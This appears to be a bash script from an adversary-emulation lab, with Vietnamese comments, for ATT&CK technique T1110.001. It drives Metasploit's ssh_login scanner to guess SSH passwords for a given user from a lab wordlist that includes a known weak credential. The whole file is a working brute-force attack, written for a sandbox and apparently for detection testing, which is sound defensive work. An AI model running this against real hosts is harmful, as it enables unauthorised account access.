#!/bin/bash
# D16 — T1110.001 Password Guessing bằng Metasploit thật.
#   --target <ip> --user <name> [--threads 4]
# Chạy auxiliary/scanner/ssh/ssh_login với PASS_FILE là wordlist của lab
# (chứa summer2024 — credential yếu của srv1 trong scenario 02).
# Chỉ chạy trong sandbox, msfconsole khởi động chậm (~30-60s) nên attack này
# cần timeout_seconds >= 600 trong YAML. Thoát 0 khi quét xong; dòng
# "[+] ... Login Successful" trong output là bằng chứng tìm được credential.
source "$(dirname "$0")/_lib.sh"; parse_args "$@"; require ARG_target; require ARG_user
WORDLIST="$(dirname "$0")/wordlist.txt"
log "msf ssh_login $ARG_target user=$ARG_user ($(wc -l < "$WORDLIST") mat khau)"
MSF=/usr/src/metasploit-framework/msfconsole
command -v msfconsole >/dev/null 2>&1 && MSF=msfconsole
"$MSF" -q -x \
  "use auxiliary/scanner/ssh/ssh_login; set RHOSTS $ARG_target; set RPORT 22; set USERNAME $ARG_user; set PASS_FILE $WORDLIST; set STOP_ON_SUCCESS true; set THREADS ${ARG_threads:-4}; set VERBOSE false; run; exit"
